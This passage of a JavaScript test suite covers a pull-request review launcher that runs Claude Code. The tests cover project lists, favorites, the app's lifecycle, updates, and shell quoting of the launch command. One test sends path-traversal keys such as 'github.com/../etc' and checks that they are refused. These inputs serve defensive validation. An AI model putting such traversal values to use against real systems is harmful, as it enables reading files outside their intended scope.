  const account = await other.fetch('/api/account', asPage)
  assert.equal(account.status, 200)
  assert.deepEqual(await json(account), { username: null })
})

test('a request whose head is under review in its worktree is held: opened, or reviewed again anyway', async (t) => {
  const project = await repository(t, 'https://github.com/shop/web.git')
  const git = (/** @type {string[]} */ ...args) =>
    run('git', ['-C', project, '-c', 'user.name=t', '-c', 'user.email=t@t', ...args])
  assert.equal((await git('commit', '-q', '--allow-empty', '-m', 'base')).code, 0)
  const worktree = path.join(stateDir, 'worktrees', 'web-12')
  const added = await git('worktree', 'add', '--detach', '-q', worktree, 'HEAD')
  assert.equal(added.code, 0, added.stderr)
  const real = (
    await run('git', ['-C', worktree, 'rev-parse', '--show-toplevel'])
  ).stdout.trim()
  // The worktree at the request's head, as prepare.mjs makes it: the fake one gh lists.
  const gitDir = (
    await run('git', ['-C', worktree, 'rev-parse', '--absolute-git-dir'])
  ).stdout.trim()
  await writeFile(path.join(gitDir, 'HEAD'), `${PR.headRefOid}\n`)
  const held = reviewDir(real, 'rev-held')
  // The state is the suite's: the next tests find no worktree of #12.
  t.after(() =>
    Promise.all(
      [worktree, path.dirname(path.dirname(held))].map((one) =>
        rm(one, { recursive: true, force: true }),
      ),
    ),
  )
  await writeReview(held, {
    id: 'rev-held',
    status: 'reviewing',
    createdAt: 'now',
    headSha: PR.headRefOid,
    mr: { url: PR.url },
  })
  const home = await startHome(t, project)
  const listed = await json(await home.fetch('/api/home/requests'))
  const twelve = listed.requests.find((/** @type {any} */ one) => one.number === 12)
  assert.equal(twelve.head, PR.headRefOid)
  assert.deepEqual(twelve.review, {
    status: 'reviewing',
    createdAt: 'now',
    headSha: PR.headRefOid,
  })
  const pick = (/** @type {object} */ body) =>
    home.fetch('/api/home/pick', { method: 'POST', body: JSON.stringify(body) })
  const refused = await pick({ url: PR.url, action: 'review' })
  assert.equal(refused.status, 409)
  const said = await json(refused)
  assert.equal(said.stop.kind, 'held')
  assert.equal(said.stop.review, held)
  assert.match(said.error, /is not settled yet/)
  const again = await pick({ url: PR.url, action: 'review', again: true })
  assert.equal(again.status, 202)
  assert.deepEqual(await json(again), {
    started: 'review',
    via: 'session',
    command: `/tranchant review ${PR.url} --again`,
  })
  assert.deepEqual(home.output().trim().split('\n').slice(1), [
    `REVIEW ${PR.url} --again`,
  ])
  // The stop's review, not the newest: and only a review of this request here.
  const other = await startHome(t, project)
  await other.fetch('/api/home/requests')
  const pickThere = (/** @type {object} */ body) =>
    other.fetch('/api/home/pick', { method: 'POST', body: JSON.stringify(body) })
  const stranger = await pickThere({ url: PR.url, action: 'open', review: stateDir })
  assert.equal(stranger.status, 404)
  const opened = await pickThere({ url: PR.url, action: 'open', review: held })
  assert.equal(opened.status, 202)
  assert.deepEqual(other.output().trim().split('\n').slice(1), [`OPEN ${held}`])
})

test('the newest review of a request is the one opened, a mangled one skipped', async (t) => {
  const project = await repository(t, 'git@github.com:shop/web.git')
  const older = reviewDir(project, 'rev-old')
  const newer = reviewDir(project, 'rev-new')
  for (const [dir, status] of [
    [older, 'complete'],
    [newer, 'reviewing'],
  ])
    await writeReview(dir, {
      id: path.basename(dir),
      status,
      createdAt: status,
      mr: { url: PR.url },
    })
  await utimes(path.join(older, 'review.json'), new Date(1000), new Date(1000))
  // Half written, as prepare.mjs may leave it for a moment: skipped, the rest still read.
  const mangled = reviewDir(project, 'rev-mangled')
  await mkdir(mangled, { recursive: true })
  await writeFile(path.join(mangled, 'review.json'), '{"id": "rev-mang')
  const home = await startHome(t, project)
  const listed = await json(await home.fetch('/api/home/requests'))
  assert.deepEqual(listed.requests[0].review, {
    status: 'reviewing',
    createdAt: 'reviewing',
  })
  const opened = await home.fetch('/api/home/pick', {
    method: 'POST',
    body: JSON.stringify({ url: PR.url, action: 'open' }),
  })
  assert.equal(opened.status, 202)
  assert.deepEqual(home.output().trim().split('\n').slice(1), [`OPEN ${newer}`])
})

test('a CLI that is not installed is said as such, with no login command to run', async (t) => {
  const project = await repository(t, 'git@github.com:shop/web.git')
  const home = await startHome(t, project, {
    env: { TRANCHANT_GH: path.join(fakeDir, 'no-gh') },
  })
  const said = await json(await home.fetch('/api/home'))
  const [login] = said.logins
  assert.equal(login.tool, 'gh')
  assert.equal(login.ok, false)
  assert.equal(login.ran, false)
  assert.match(login.said, /is not installed, or not on the PATH/)
  assert.equal(login.command, undefined)
})

test('a login the forge cannot name still opens: logged in, its name left out', async (t) => {
  const project = await repository(t, 'git@github.com:shop/web.git')
  await writeFile(path.join(fakeDir, 'no-user'), '')
  t.after(() => rm(path.join(fakeDir, 'no-user'), { force: true }))
  const home = await startHome(t, project)
  const [login] = (await json(await home.fetch('/api/home'))).logins
  assert.deepEqual(login, {
    tool: 'gh',
    host: 'github.com',
    ok: true,
    command: 'gh auth login',
  })
})

test('a CLI the list does not need, slow to answer, is left out rather than holding the opening', async (t) => {
  const project = await repository(t, 'git@github.com:shop/web.git')
  await writeFile(path.join(fakeDir, 'slow-glab'), '')
  t.after(() => rm(path.join(fakeDir, 'slow-glab'), { force: true }))
  const home = await startHome(t, project, { env: { TRANCHANT_ASIDE_MS: '200' } })
  const asked = Date.now()
  const { logins } = await json(await home.fetch('/api/home'))
  assert.ok(Date.now() - asked < 2500)
  assert.equal(logins[0].ok, true)
  assert.deepEqual(logins[1], {
    tool: 'glab',
    host: 'gitlab.com',
    ok: false,
    ran: false,
    said: 'glab did not answer within 0.2 seconds',
  })
})

test('a folder that is no checkout has no forge: its reason, and both CLIs on their public hosts', async (t) => {
  const project = await tempDir(t, 'tranchant-plain-')
  const home = await startHome(t, project)
  const said = await json(await home.fetch('/api/home'))
  assert.equal(said.forge, undefined)
  assert.match(said.reason, /is not a git checkout$/)
  assert.deepEqual(
    said.logins.map((/** @type {any} */ one) => [one.tool, one.host, one.ok, one.who]),
    [
      ['gh', 'github.com', true, 'kev'],
      ['glab', 'gitlab.com', true, 'kev'],
    ],
  )
  assert.equal((await home.fetch('/api/home/requests')).status, 409)
})

const projectsFile = () => path.join(configDir, 'tranchant', 'projects.json')

/** The projects of a list on gitlab.com. @param {any} listed */
const glabOf = (listed) =>
  listed.projects.filter((/** @type {any} */ one) => one.host === 'gitlab.com')

test('outside a project, the home lists the projects each CLI reaches, and keeps the favorites in projects.json', async (t) => {
  // The lists of the tests above noted their checkouts.
  await rm(projectsFile(), { force: true })
  t.after(() => rm(projectsFile(), { force: true }))
  const plain = await tempDir(t, 'tranchant-plain-')
  const home = await startHome(t, plain)
  const listed = await json(await home.fetch('/api/home/projects'))
  assert.deepEqual(listed.hosts, [
    { tool: 'gh', host: 'github.com' },
    { tool: 'glab', host: 'gitlab.com' },
  ])
  assert.deepEqual(listed.commands, [
    'gh api --hostname github.com user/repos?affiliation=owner,collaborator,organization_member&sort=pushed&per_page=100',
    'glab api --hostname gitlab.com projects?membership=true&archived=false&order_by=last_activity_at&per_page=100&simple=true',
  ])
  // The archived one and the one whose path a shell would read as more are left out; the most recently active first, whatever their host.
  assert.deepEqual(listed.projects, [
    {
      key: 'gitlab.com/team/infra',
      tool: 'glab',
      host: 'gitlab.com',
      path: 'team/infra',
      web: 'https://gitlab.com/team/infra',
      pushedAt: '2026-12-04T10:00:00Z',
    },
    {
      key: 'github.com/shop/web',
      tool: 'gh',
      host: 'github.com',
      path: 'shop/web',
      web: 'https://github.com/shop/web',
      description: 'The shop',
      pushedAt: '2026-12-03T10:00:00Z',
    },
  ])
  assert.deepEqual(listed.favorites, [])
  assert.equal(listed.partial, false)

  const star = (/** @type {object} */ body) =>
    home.fetch('/api/home/favorite', { method: 'POST', body: JSON.stringify(body) })
  for (const key of ['github.com/../etc', 'github.com/shop/..', 'github.com/shop/.'])
    assert.equal((await star({ key, on: true })).status, 400, key)
  assert.equal((await star({ key: 'github.com/shop/web' })).status, 400)
  assert.deepEqual(await json(await star({ key: 'gitlab.com/team/infra', on: true })), {
    favorites: ['gitlab.com/team/infra'],
  })
  // Keys are read in lower case, as both forges read paths.
  assert.deepEqual(await json(await star({ key: 'GitHub.com/Shop/Web', on: true })), {
    favorites: ['gitlab.com/team/infra', 'github.com/shop/web'],
  })
  assert.deepEqual(await json(await star({ key: 'gitlab.com/team/infra', on: false })), {
    favorites: ['github.com/shop/web'],
  })
  assert.deepEqual(JSON.parse(await readFile(projectsFile(), 'utf8')), {
    version: 1,
    favorites: ['github.com/shop/web'],
    checkouts: {},
  })
  assert.deepEqual((await json(await home.fetch('/api/home'))).favorites, [
    'github.com/shop/web',
  ])

  // One forge refusing its list leaves the other's standing.
  await writeFile(path.join(fakeDir, 'glab-projects-fail'), '')
  t.after(() => rm(path.join(fakeDir, 'glab-projects-fail'), { force: true }))
  const half = await json(await home.fetch('/api/home/projects'))
  assert.deepEqual(
    half.projects.map((/** @type {any} */ one) => one.key),
    ['github.com/shop/web'],
  )
  assert.deepEqual(half.refused, [
    {
      tool: 'glab',
      host: 'gitlab.com',
      said: 'glab cannot list your projects: HTTP 403: insufficient scope',
    },
  ])
})

test('the projects of a host are asked a page after another, and the list says when a host has more than it asks', async (t) => {
  const home = await startHome(t, await tempDir(t, 'tranchant-plain-'))

  await writeFile(path.join(fakeDir, 'glab-projects-pages'), '')
  t.after(() => rm(path.join(fakeDir, 'glab-projects-pages'), { force: true }))
  const paged = await json(await home.fetch('/api/home/projects'))
  assert.equal(glabOf(paged).length, 101)
  assert.equal(paged.partial, false)
  await rm(path.join(fakeDir, 'glab-projects-pages'))

  await writeFile(path.join(fakeDir, 'glab-projects-endless'), '')
  t.after(() => rm(path.join(fakeDir, 'glab-projects-endless'), { force: true }))
  const capped = await json(await home.fetch('/api/home/projects'))
  assert.equal(glabOf(capped).length, 500)
  assert.equal(capped.partial, true)
})

test('a projects.json of another version or shape is read as empty and never overwritten; the list stands without it', async (t) => {
  t.after(() => rm(projectsFile(), { force: true }))
  await mkdir(path.dirname(projectsFile()), { recursive: true })
  await writeFile(
    projectsFile(),
    JSON.stringify({ version: 1, favorites: 'github.com/a/b', checkouts: {} }),
  )
  const shaped = await startHome(t, await tempDir(t, 'tranchant-plain-'))
  assert.ok((await json(await shaped.fetch('/api/home'))).projectsProblem)
  await writeFile(projectsFile(), JSON.stringify({ version: 9, favorites: ['x'] }))
  const inside = await startHome(
    t,
    await repository(t, 'https://github.com/shop/web.git'),
  )
  const listed = await inside.fetch('/api/home/requests')
  assert.equal(listed.status, 200)
  assert.match((await json(listed)).projectsProblem, /is not version 1$/)
  const home = await startHome(t, await tempDir(t, 'tranchant-plain-'))
  const said = await json(await home.fetch('/api/home'))
  assert.deepEqual(said.favorites, [])
  assert.match(said.projectsProblem, /is not version 1$/)
  const refused = await home.fetch('/api/home/favorite', {
    method: 'POST',
    body: JSON.stringify({ key: 'github.com/shop/web', on: true }),
  })
  assert.equal(refused.status, 409)
  assert.deepEqual(JSON.parse(await readFile(projectsFile(), 'utf8')), {
    version: 9,
    favorites: ['x'],
  })
})

test('Assigned to me and Mine list across projects, each request with its project; a review requested is said before an assignment', async (t) => {
  const plain = await tempDir(t, 'tranchant-plain-')
  const home = await startHome(t, plain)
  assert.equal((await home.fetch('/api/home/across?which=all')).status, 400)
  const assigned = await json(await home.fetch('/api/home/across?which=assigned'))
  assert.deepEqual(
    assigned.requests.map((/** @type {any} */ one) => [
      one.project,
      one.number,
      one.forMe,
      one.mine,
    ]),
    [
      ['github.com/shop/api', 4, 'assigned', false],
      ['github.com/shop/api', 3, 'requested', false],
      ['gitlab.com/shop/web', 7, 'requested', false],
      ['gitlab.com/shop/web', 8, undefined, true],
    ],
  )
  assert.deepEqual(assigned.commands, [
    'gh api --hostname github.com search/issues?q=is:pr+is:open+archived:false+user-review-requested:@me&sort=updated&order=desc&per_page=100',
    'gh api --hostname github.com search/issues?q=is:pr+is:open+archived:false+assignee:@me&sort=updated&order=desc&per_page=100',
    'glab api --hostname gitlab.com merge_requests?scope=all&reviewer_username=kev&state=opened&order_by=updated_at&per_page=100',
    'glab api --hostname gitlab.com merge_requests?scope=assigned_to_me&state=opened&order_by=updated_at&per_page=100',
  ])
  assert.equal(assigned.partial, false)
  const mine = await json(await home.fetch('/api/home/across?which=mine'))
  assert.deepEqual(
    mine.requests
      .filter((/** @type {any} */ one) => one.tool === 'gh')
      .map((/** @type {any} */ one) => [one.number, one.mine]),
    [[5, true]],
  )
  // A request listed across projects is one a pick may name; with no checkout of it, it is refused.
  const picked = await home.fetch('/api/home/pick', {
    method: 'POST',
    body: JSON.stringify({ url: 'https://github.com/shop/api/pull/3', action: 'review' }),
  })
  assert.equal(picked.status, 409)
  assert.match(
    (await json(picked)).error,
    /^this session runs in .*: run tranchant in a checkout of github\.com\/shop\/api/,
  )
})

test('a project’s list opens from anywhere; its checkout, noted when the app opened in it, runs the app’s picks', async (t) => {
  await rm(projectsFile(), { force: true })
  t.after(() => rm(projectsFile(), { force: true }))
  t.after(() => rm(path.join(fakeDir, 'terminal.txt'), { force: true }))
  // Its origin spelled in another case than the forge's: the same project.
  const project = await repository(t, 'https://github.com/Shop/Web.git')
  const reviewed = reviewDir(project, 'rev-12')
  await writeReview(reviewed, {
    id: 'rev-12',
    status: 'reviewing',
    createdAt: 'yesterday',
    mr: { url: PR.url },
  })
  const inside = await startHome(t, project)
  const here = await json(await inside.fetch('/api/home/requests'))
  assert.equal(here.project, 'github.com/shop/web')
  assert.equal(here.checkout, project)
  assert.deepEqual(JSON.parse(await readFile(projectsFile(), 'utf8')), {
    version: 1,
    favorites: [],
    last: 'github.com/shop/web',
    checkouts: { 'github.com/shop/web': project },
  })

  const plain = await tempDir(t, 'tranchant-plain-')
  // A session runs its picks in its own folder: another project's checkout is not its.
  const session = await startHome(t, plain)
  const seen = await json(
    await session.fetch('/api/home/requests?project=github.com%2Fshop%2Fweb'),
  )
  assert.equal(seen.checkout, undefined)
  assert.match(seen.noCheckout, /^this session runs in /)
  assert.equal((await session.fetch('/api/home/requests?project=x')).status, 400)
  assert.deepEqual(
    await json(await session.fetch('/api/home/requests?project=bitbucket.org%2Fa%2Fb')),
    { error: 'not logged in to bitbucket.org' },
  )

  const app = await startHome(t, plain, { standalone: true })
  const there = await json(
    await app.fetch('/api/home/requests?project=github.com%2Fshop%2Fweb'),
  )
  assert.equal(there.checkout, project)
  assert.equal(there.requests.length, 4)
  // Its review is read, and opened, in that checkout.
  assert.deepEqual(there.requests[0].review, {
    status: 'reviewing',
    createdAt: 'yesterday',
  })
  const opened = await app.fetch('/api/home/pick', {
    method: 'POST',
    body: JSON.stringify({ url: PR.url, action: 'open' }),
  })
  assert.equal(opened.status, 202)
  assert.deepEqual(
    JSON.parse(await readFile(path.join(fakeDir, 'terminal.txt'), 'utf8')),
    [project, pickLine(project, `/tranchant ${reviewed}`)],
  )
  const started = await app.fetch('/api/home/pick', {
    method: 'POST',
    body: JSON.stringify({ url: MINE.url, action: 'review' }),
  })
  assert.equal(started.status, 202)
  assert.deepEqual(
    JSON.parse(await readFile(path.join(fakeDir, 'terminal.txt'), 'utf8')),
    [project, pickLine(project, `/tranchant review ${MINE.url}`)],
  )
  // A checkout whose origin no longer names the project is not its checkout any more.
  const ran = await run('git', [
    '-C',
    project,
    'remote',
    'set-url',
    'origin',
    'https://github.com/shop/other.git',
  ])
  assert.equal(ran.code, 0, ran.stderr)
  const moved = await json(
    await app.fetch('/api/home/requests?project=github.com%2Fshop%2Fweb'),
  )
  assert.equal(moved.checkout, undefined)
  assert.match(
    moved.noCheckout,
    /, its checkout, is not one of github\.com\/shop\/web now/,
  )
  await rm(project, { recursive: true, force: true })
  const gone = await json(
    await app.fetch('/api/home/requests?project=github.com%2Fshop%2Fweb'),
  )
  assert.match(gone.noCheckout, /, its checkout, is gone/)
})

test('in the app, a request of Assigned to me runs in its project’s checkout', async (t) => {
  await rm(projectsFile(), { force: true })
  t.after(() => rm(projectsFile(), { force: true }))
  t.after(() => rm(path.join(fakeDir, 'terminal.txt'), { force: true }))
  const project = await repository(t, 'https://gitlab.com/shop/web.git')
  const inside = await startHome(t, project)
  assert.equal((await json(await inside.fetch('/api/home/requests'))).checkout, project)
  const app = await startHome(t, await tempDir(t, 'tranchant-plain-'), {
    standalone: true,
  })
  const assigned = await json(await app.fetch('/api/home/across?which=assigned'))
  const mr = assigned.requests.find((/** @type {any} */ one) => one.number === 7)
  assert.equal(mr.project, 'gitlab.com/shop/web')
  const started = await app.fetch('/api/home/pick', {
    method: 'POST',
    body: JSON.stringify({ url: mr.url, action: 'review' }),
  })
  assert.equal(started.status, 202)
  assert.deepEqual(
    JSON.parse(await readFile(path.join(fakeDir, 'terminal.txt'), 'utf8')),
    [project, pickLine(project, `/tranchant review ${mr.url}`)],
  )
})

test('the terminal runs an interactive claude in the project, its API keys removed, every word quoted', () => {
  assert.match(
    claudeLine('/repo', { run: '/tranchant review x', plugin: "/it's/plugin" }),
    / claude --plugin-dir '\/it'\\''s\/plugin' '\/tranchant review x'$/,
  )
  assert.equal(
    claudeLine("/Users/me/it's here", '/tranchant review https://x/pull/1'),
    "cd '/Users/me/it'\\''s here' && env -u ANTHROPIC_API_KEY -u ANTHROPIC_AUTH_TOKEN claude '/tranchant review https://x/pull/1'",
  )
  // Trust this folder: claude on no prompt.
  assert.equal(
    claudeLine('/repo', undefined),
    "cd '/repo' && env -u ANTHROPIC_API_KEY -u ANTHROPIC_AUTH_TOKEN claude",
  )
  assert.equal(
    claudeLine('C:\\repo', undefined, 'win32'),
    "Set-Location -LiteralPath 'C:\\repo'; Remove-Item Env:ANTHROPIC_API_KEY, Env:ANTHROPIC_AUTH_TOKEN -ErrorAction SilentlyContinue; claude",
  )
})

test(
  "standalone, the settings' terminal: named before a pick, and run on it with the project and the session",
  {
    skip: process.platform === 'win32',
  },
  async (t) => {
    const project = await repository(t, 'https://github.com/shop/web.git')
    const settings = path.join(configDir, 'tranchant', 'settings.json')
    const ran = path.join(fakeDir, 'setting.txt')
    await mkdir(path.dirname(settings), { recursive: true })
    await writeFile(
      settings,
      JSON.stringify({ version: 1, terminal: `printf '%s\\n' {dir} {command} > ${ran}` }),
    )
    t.after(() => rm(settings, { force: true }))
    t.after(() => rm(ran, { force: true }))
    // TRANCHANT_TERMINAL would win over the setting.
    const home = await startHome(t, project, {
      standalone: true,
      env: { TRANCHANT_TERMINAL: '' },
    })
    assert.deepEqual((await json(await home.fetch('/api/home'))).terminal, {
      name: 'printf',
    })
    await json(await home.fetch('/api/home/requests'))
    const started = await home.fetch('/api/home/pick', {
      method: 'POST',
      body: JSON.stringify({ url: MINE.url, action: 'comments' }),
    })
    assert.equal(started.status, 202)
    const line = pickLine(project, `/tranchant comments ${MINE.url}`)
    assert.deepEqual(await json(started), {
      started: 'comments',
      via: 'terminal',
      terminal: 'printf',
      command: line,
    })
    const [dir, sh, c, held] = (await readFile(ran, 'utf8')).trimEnd().split('\n')
    assert.deepEqual([dir, sh, c], [project, 'sh', '-c'])
    assert.ok(held?.startsWith(`${line} || {`), held)
  },
)

test('standalone, with a Claude Code that has no background sessions, a pick opens a terminal running claude on its command; one that cannot open gives the command to paste', async (t) => {
  const project = await repository(t, 'https://github.com/shop/web.git')
  const home = await startHome(t, project, { standalone: true })
  t.after(() => rm(path.join(fakeDir, 'terminal.txt'), { force: true }))
  // Recorded for the next `tranchant`, while it runs.
  const record = JSON.parse(await readFile(appRecord(project), 'utf8'))
  assert.deepEqual(
    { url: record.url, project: record.project },
    { url: home.base, project },
  )
  const said = await json(await home.fetch('/api/home'))
  assert.equal(said.standalone, true)
  // The terminal a pick opens, said before one is picked.
  assert.deepEqual(said.terminal, { name: 'terminal' })
  await json(await home.fetch('/api/home/requests'))
  const pick = (/** @type {object} */ body) =>
    home.fetch('/api/home/pick', { method: 'POST', body: JSON.stringify(body) })
  const line = pickLine(project, `/tranchant review ${PR.url}`)
  const started = await pick({ url: PR.url, action: 'review' })
  assert.equal(started.status, 202)
  assert.deepEqual(await json(started), {
    started: 'review',
    via: 'terminal',
    terminal: 'terminal',
    command: line,
  })
  assert.deepEqual(
    JSON.parse(await readFile(path.join(fakeDir, 'terminal.txt'), 'utf8')),
    [project, line],
  )
  await writeFile(path.join(fakeDir, 'no-terminal'), '')
  t.after(() => rm(path.join(fakeDir, 'no-terminal'), { force: true }))
  const refused = await pick({ url: MINE.url, action: 'comments' })
  assert.equal(refused.status, 502)
  assert.deepEqual(await json(refused), {
    error: 'the terminal did not open: Terminal got an error: not allowed',
    command: pickLine(project, `/tranchant comments ${MINE.url}`),
    settings: path.join(configDir, 'tranchant', 'settings.json'),
  })
  // Refused, not held: it can be picked again at once.
  assert.equal((await pick({ url: MINE.url, action: 'comments' })).status, 502)
  // No session reads it: nothing printed past READY.
  assert.deepEqual(home.output().trim().split('\n').slice(1), [])
})

test('standalone, the app stops once no page has asked anything for a while, and its record goes', async (t) => {
  const project = await repository(t, 'git@github.com:shop/web.git')
  const home = await startHome(t, project, {
    standalone: true,
    env: { TRANCHANT_IDLE_MS: '400' },
  })
  assert.ok(existsSync(appRecord(project)))
  await Promise.race([home.ended, sleep(5000)])
  assert.ok(!existsSync(appRecord(project)))
})

test('tranchant opens the app of the folder’s project, opens it again rather than a second, and stops it', async (t) => {
  const project = await repository(t, 'git@github.com:shop/web.git')
  const opened = path.join(fakeDir, 'browser.txt')
  const browser = path.join(fakeDir, 'browser')
  await writeFile(
    browser,
    `#!${process.execPath}\nrequire('node:fs').appendFileSync(${JSON.stringify(opened)}, process.argv[2] + '\\n')\n`,
  )
  await chmod(browser, 0o755)
  const env = { ...testEnv(), TRANCHANT_BROWSER: browser }
  const inside = path.join(project, 'src')
  await mkdir(inside)
  t.after(() => run(process.execPath, [APP, 'stop', '--project', project], { env }))

  const first = await run(process.execPath, [APP], { env, cwd: inside })
  assert.equal(first.code, 0, first.stderr)
  const url = /^Tranchant is open for (.+): (http:\/\/127\.0\.0\.1:\d+)$/m.exec(
    first.stdout,
  )
  assert.equal(url?.[1], project, first.stdout)
  const health = await json(await fetch(`${url?.[2]}/api/health`))
  assert.equal(health.home, project)

  const again = await run(process.execPath, [APP, '--no-open'], { env, cwd: project })
  assert.equal(again.code, 0, again.stderr)
  assert.equal(
    again.stdout.trim(),
    `Tranchant is already open for ${project}: ${url?.[2]}`,
  )
  // The browser opened once, on the first: the second was told not to.
  for (let tries = 0; tries < 50 && !existsSync(opened); tries++) await sleep(50)
  assert.equal((await readFile(opened, 'utf8')).trim(), url?.[2])

  const stopped = await run(process.execPath, [APP, 'stop'], { env, cwd: project })
  assert.equal(stopped.stdout.trim(), `Tranchant stopped for ${project}.`)
  assert.ok(!existsSync(appRecord(project)))
  // Outside a checkout, the folder's own app: it lists the user's projects.
  const plain = await tempDir(t, 'tranchant-plain-')
  t.after(() => run(process.execPath, [APP, 'stop', '--project', plain], { env }))
  const outside = await run(process.execPath, [APP, '--no-open'], { env, cwd: plain })
  assert.equal(outside.code, 0, outside.stderr)
  assert.match(outside.stdout, /^Tranchant is open for .*tranchant-plain-/m)
})

/** What /api/health answers at `url`. @param {string} url */
const healthAt = async (url) => json(await fetch(`${url}/api/health`))

/** What a `noting` program was given, a call each. @param {string} file */
const notedBy = async (file) =>
  (await readFile(`${file}.txt`, 'utf8').catch(() => ''))
    .split('\n')
    .filter(Boolean)
    .map((line) => JSON.parse(line))

/** @param {string} file */
const jsonIn = async (file) => JSON.parse(await readFile(file, 'utf8'))

/** A host's session says what it does: `agents` of its agents at work. @param {string} session @param {number} agents */
const doing = (session, agents) =>
  run(process.execPath, [path.join(SCRIPTS, 'host.mjs'), 'state', '--session', session], {
    env: testEnv(),
    input: JSON.stringify({
      status: agents ? 'busy' : 'idle',
      agents,
      queued: 0,
      reviews: [],
    }),
  })

/** The npm package staged in a folder of its own: another copy of this Tranchant, at the same version. @param {any} t */
async function staged(t) {
  const out = path.join(await tempDir(t, 'tranchant-pack-'), 'package')
  pack(REPOSITORY, out)
  return {
    command: path.join(out, 'tranchant.mjs'),
    root: await realpath(path.join(out, 'plugin')),
  }
}

/** A program that notes its arguments in `<fakes>/<name>.txt`, then runs `body`. @param {string} name @param {string} [body] */
async function noting(name, body = '') {
  const file = path.join(fakeDir, name)
  await writeFile(
    file,
    `#!${process.execPath}\nrequire('node:fs').appendFileSync(${JSON.stringify(`${file}.txt`)}, JSON.stringify(process.argv.slice(2)) + '\\n')\n${body}\n`,
  )
  await chmod(file, 0o755)
  return file
}

test('tranchant replaces the app of another Tranchant on its port, and leaves one of a newer format', async (t) => {
  const project = await repository(t, 'git@github.com:shop/web.git')
  const env = { ...testEnv(), TRANCHANT_BROWSER: await noting('browser') }
  const other = await staged(t)
  t.after(() => run(process.execPath, [APP, 'stop', '--project', project], { env }))

  const first = await run(process.execPath, [other.command, '--no-open'], {
    env,
    cwd: project,
  })
  assert.equal(first.code, 0, first.stderr)
  const url = /: (http:\/\/127\.0\.0\.1:\d+)$/m.exec(first.stdout)?.[1] ?? ''
  assert.equal((await healthAt(url)).root, other.root)
  const record = JSON.parse(await readFile(appRecord(project), 'utf8'))
  assert.deepEqual(
    { format: record.format, root: record.root, url: record.url },
    { format: 1, root: other.root, url },
  )

  // Every running app handed over to this code, where its page already is.
  const handed = await run(process.execPath, [APP, 'handover'], { env })
  assert.equal(handed.code, 0, handed.stderr)
  assert.equal(
    handed.stdout.trim(),
    `Tranchant for ${project}: now runs from ${tilde(PLUGIN_ROOT)}, on ${url}`,
  )
  assert.equal((await healthAt(url)).root, PLUGIN_ROOT)
  assert.equal((await run(process.execPath, [APP, 'handover'], { env })).stdout, '')

  // Opening it with the other copy replaces it the same way.
  const again = await run(process.execPath, [other.command, '--no-open'], {
    env,
    cwd: project,
  })
  assert.equal(again.code, 0, again.stderr)
  assert.deepEqual(again.stdout.trim().split('\n').slice(0, 2), [
    `Tranchant updated: now runs from ${tilde(other.root)}.`,
    `Tranchant is open for ${project}: ${url}`,
  ])
  assert.equal((await healthAt(url)).root, other.root)

  // A record of a format this code does not know: a newer Tranchant's, left running.
  const newer = JSON.parse(await readFile(appRecord(project), 'utf8'))
  await writeFile(appRecord(project), JSON.stringify({ ...newer, format: 99 }))
  const kept = await run(process.execPath, [APP, '--no-open'], { env, cwd: project })
  assert.match(
    kept.stdout,
    /^Tranchant is already open for .*\nA newer Tranchant runs it/,
  )
  assert.equal((await healthAt(url)).root, other.root)
  assert.equal((await run(process.execPath, [APP, 'handover'], { env })).stdout, '')

  // An app whose project's folder is gone is stopped, not started again nowhere.
  await writeFile(appRecord(project), JSON.stringify(newer))
  await rm(project, { recursive: true })
  const gone = await run(process.execPath, [APP, 'handover'], { env })
  assert.equal(gone.code, 0, gone.stderr)
  assert.equal(
    gone.stdout.trim(),
    `Tranchant for ${project}: stopped, its folder is gone`,
  )
  assert.ok(!existsSync(appRecord(project)))
})

test('tranchant update installs the latest package with npm, then brings Claude Code’s plugin to it; a clone is not npm’s to update', async (t) => {
  const project = await repository(t, 'git@github.com:shop/web.git')
  const claude = await tempDir(t, 'tranchant-claude-')
  const plugin = await tempDir(t, 'tranchant-plugin-')
  await mkdir(path.join(plugin, '.claude-plugin'))
  await writeFile(
    path.join(plugin, '.claude-plugin', 'plugin.json'),
    JSON.stringify({ name: 'tranchant', version: '0.0.1' }),
  )
  await mkdir(path.join(claude, 'plugins'))
  await writeFile(
    path.join(claude, 'plugins', 'installed_plugins.json'),
    JSON.stringify({
      version: 2,
      plugins: { 'tranchant@tranchant': [{ scope: 'user', installPath: plugin }] },
    }),
  )
  const npm = await noting(
    'npm',
    "if (process.argv[2] === 'view') console.log(require('node:fs').existsSync(__dirname + '/npm-newer') ? '999.0.0' : '0.0.1')",
  )
  const tool = await noting('claude-plugin')
  const env = {
    ...testEnv(),
    TRANCHANT_NPM: npm,
    TRANCHANT_CLAUDE: tool,
    CLAUDE_CONFIG_DIR: claude,
  }
  t.after(() =>
    Promise.all([`${npm}.txt`, `${tool}.txt`].map((one) => rm(one, { force: true }))),
  )

  const clone = await run(process.execPath, [APP, 'update'], { env })
  assert.equal(clone.code, 0, clone.stderr)
  assert.match(
    clone.stdout,
    /^This tranchant runs from .*, not from npm: update that folder/,
  )
  assert.deepEqual(await notedBy(npm), [])

  const other = await staged(t)
  const { version } = JSON.parse(
    await readFile(path.join(other.root, '.claude-plugin', 'plugin.json'), 'utf8'),
  )
  const updated = await run(process.execPath, [other.command, 'update'], { env })
  assert.equal(updated.code, 0, updated.stderr)
  assert.match(updated.stdout, new RegExp(`^tranchant ${version} is the latest\\.$`, 'm'))
  assert.deepEqual(await notedBy(npm), [
    ['install', '-g', 'tranchant@latest'],
    ['view', 'tranchant', 'version'],
  ])
  assert.deepEqual(await notedBy(tool), [
    ['plugin', 'marketplace', 'update', 'tranchant'],
    ['plugin', 'update', 'tranchant@tranchant'],
  ])

  // The page's Update: offered by the app from npm when npm has a newer release, never by a clone's.
  await writeFile(path.join(fakeDir, 'npm-newer'), '')
  t.after(() => rm(path.join(fakeDir, 'npm-newer'), { force: true }))
  const home = await startHome(t, project, { standalone: true, env })
  const here = await json(await home.fetch('/api/home/update'))
  assert.deepEqual(here, { version, updating: false })
  const refused = await home.fetch('/api/home/update', { method: 'POST' })
  assert.equal(refused.status, 409)
  assert.match((await json(refused)).error, /not from npm/)

  const opened = await run(process.execPath, [other.command, '--no-open'], {
    env,
    cwd: await tempDir(t, 'tranchant-plain-'),
  })
  const url = /: (http:\/\/127\.0\.0\.1:\d+)$/m.exec(opened.stdout)?.[1] ?? ''
  const plain = /^Tranchant is open for (.+): /m.exec(opened.stdout)?.[1] ?? ''
  t.after(() => run(process.execPath, [APP, 'stop', '--project', plain], { env }))
  const offered = await json(
    await fetch(`${url}/api/home/update`, {
      headers: { origin: url, 'x-tranchant': 'home' },
    }),
  )
